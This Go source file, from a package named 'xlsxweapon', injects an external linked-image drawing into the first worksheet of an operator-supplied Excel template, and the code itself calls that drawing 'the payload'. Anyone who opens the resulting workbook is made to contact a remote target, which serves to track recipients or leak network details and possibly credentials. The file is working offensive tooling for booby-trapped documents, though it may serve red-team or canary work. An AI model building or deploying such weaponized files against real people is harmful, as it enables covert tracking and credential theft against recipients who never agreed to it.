package xlsxweapon

import (
	"archive/zip"
	"bytes"
	"fmt"
	"io"
	"regexp"
	"strconv"
	"strings"
)

// Inject weaponizes an operator-supplied .xlsx template in-place (returns a new
// workbook). It plants the external linked image into the first worksheet.
//
// Best-effort by design (see RestGaps): the common "first worksheet has no
// existing drawing" case is handled; a sheet that already owns a drawing is
// rejected rather than silently corrupting relationship ids. The rest of the
// template — content, styles, macros, other sheets — is copied through
// byte-for-byte.
func Inject(src []byte, o Options) ([]byte, error) {
	if err := o.normalize(); err != nil {
		return nil, err
	}
	zr, err := zip.NewReader(bytes.NewReader(src), int64(len(src)))
	if err != nil {
		return nil, fmt.Errorf("not a valid .xlsx (zip): %w", err)
	}

	// Slurp every part so we can rewrite selectively.
	files := map[string][]byte{}
	var order []string
	for _, f := range zr.File {
		rc, err := f.Open()
		if err != nil {
			return nil, fmt.Errorf("read %s: %w", f.Name, err)
		}
		b, err := io.ReadAll(rc)
		rc.Close()
		if err != nil {
			return nil, fmt.Errorf("read %s: %w", f.Name, err)
		}
		files[f.Name] = b
		order = append(order, f.Name)
	}

	// Target the first worksheet (prefer sheet1.xml, else the lowest-numbered).
	sheetName := pickFirstWorksheet(order)
	if sheetName == "" {
		return nil, fmt.Errorf("no worksheet found in template (xl/worksheets/*.xml)")
	}
	sheet := string(files[sheetName])
	if strings.Contains(sheet, "<drawing ") || strings.Contains(sheet, "<drawing/>") {
		return nil, fmt.Errorf("worksheet %s already has a drawing — Inject can't merge; use Generate or a drawing-free template", sheetName)
	}
	if !strings.Contains(sheet, "</worksheet>") {
		return nil, fmt.Errorf("worksheet %s is malformed (no </worksheet>)", sheetName)
	}

	// Ensure the worksheet declares the relationships namespace, then append the
	// <drawing> element just before the closing tag.
	sheet = ensureRNamespace(sheet, "worksheet")
	sheet = strings.Replace(sheet, "</worksheet>", `<drawing r:id="rIdWpn1"/></worksheet>`, 1)
	files[sheetName] = []byte(sheet)

	// Sheet rels part: xl/worksheets/_rels/<base>.rels.
	base := sheetName[strings.LastIndex(sheetName, "/")+1:]
	relsName := "xl/worksheets/_rels/" + base + ".rels"
	drawIdx := nextDrawingIndex(order)
	drawPart := fmt.Sprintf("xl/drawings/drawing%d.xml", drawIdx)
	drawRelPart := fmt.Sprintf("xl/drawings/_rels/drawing%d.xml.rels", drawIdx)
	drawRelTarget := fmt.Sprintf("../drawings/drawing%d.xml", drawIdx)

	if existing, ok := files[relsName]; ok {
		files[relsName] = []byte(addRelationship(string(existing), "rIdWpn1",
			"http://schemas.openxmlformats.org/officeDocument/2006/relationships/drawing", drawRelTarget, ""))
	} else {
		files[relsName] = []byte(xmlHeader +
			`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
			`<Relationship Id="rIdWpn1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/drawing" Target="` + xmlAttr(drawRelTarget) + `"/>` +
			`</Relationships>`)
		order = append(order, relsName)
	}

	// The drawing + its external-image relationship (the payload).
	files[drawPart] = []byte(drawingXML)
	files[drawRelPart] = []byte(drawingRelsXML(o.Target()))
	order = append(order, drawPart, drawRelPart)

	// Content types: register the new drawing part + png default.
	ct, ok := files["[Content_Types].xml"]
	if !ok {
		return nil, fmt.Errorf("template missing [Content_Types].xml")
	}
	files["[Content_Types].xml"] = []byte(patchContentTypes(string(ct), "/"+drawPart))

	// Re-emit the zip in original order plus any appended parts.
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	seen := map[string]bool{}
	writeOne := func(name string) error {
		if seen[name] {
			return nil
		}
		seen[name] = true
		w, err := zw.Create(name)
		if err != nil {
			return err
		}
		_, err = w.Write(files[name])
		return err
	}
	for _, name := range order {
		if err := writeOne(name); err != nil {
			return nil, err
		}
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

var worksheetRe = regexp.MustCompile(`^xl/worksheets/sheet(\d+)\.xml$`)
var drawingRe = regexp.MustCompile(`^xl/drawings/drawing(\d+)\.xml$`)

func pickFirstWorksheet(names []string) string {
	best, bestN := "", 1<<30
	for _, n := range names {
		if m := worksheetRe.FindStringSubmatch(n); m != nil {
			if k, _ := strconv.Atoi(m[1]); k < bestN {
				best, bestN = n, k
			}
		}
	}
	return best
}

func nextDrawingIndex(names []string) int {
	max := 0
	for _, n := range names {
		if m := drawingRe.FindStringSubmatch(n); m != nil {
			if k, _ := strconv.Atoi(m[1]); k > max {
				max = k
			}
		}
	}
	return max + 1
}

// ensureRNamespace guarantees the relationships-namespace declaration exists on
// the given root element's opening tag.
func ensureRNamespace(xmlDoc, root string) string {
	const rns = `xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"`
	if strings.Contains(xmlDoc, rns) {
		return xmlDoc
	}
	open := "<" + root
	i := strings.Index(xmlDoc, open)
	if i < 0 {
		return xmlDoc
	}
	end := strings.IndexByte(xmlDoc[i:], '>')
	if end < 0 {
		return xmlDoc
	}
	insertAt := i + end
	return xmlDoc[:insertAt] + " " + rns + xmlDoc[insertAt:]
}

// addRelationship appends a <Relationship> before </Relationships>.
func addRelationship(rels, id, typ, target, mode string) string {
	rel := `<Relationship Id="` + xmlAttr(id) + `" Type="` + xmlAttr(typ) + `" Target="` + xmlAttr(target) + `"`
	if mode != "" {
		rel += ` TargetMode="` + xmlAttr(mode) + `"`
	}
	rel += `/>`
	if strings.Contains(rels, "</Relationships>") {
		return strings.Replace(rels, "</Relationships>", rel+"</Relationships>", 1)
	}
	return rels + rel
}

// patchContentTypes adds the drawing Override and a png Default if absent.
func patchContentTypes(ct, drawingPart string) string {
	if !strings.Contains(ct, `Extension="png"`) {
		ct = strings.Replace(ct, "<Default", `<Default Extension="png" ContentType="image/png"/><Default`, 1)
	}
	override := `<Override PartName="` + xmlAttr(drawingPart) + `" ContentType="application/vnd.openxmlformats-officedocument.drawing+xml"/>`
	if strings.Contains(ct, "</Types>") {
		return strings.Replace(ct, "</Types>", override+"</Types>", 1)
	}
	return ct + override
}
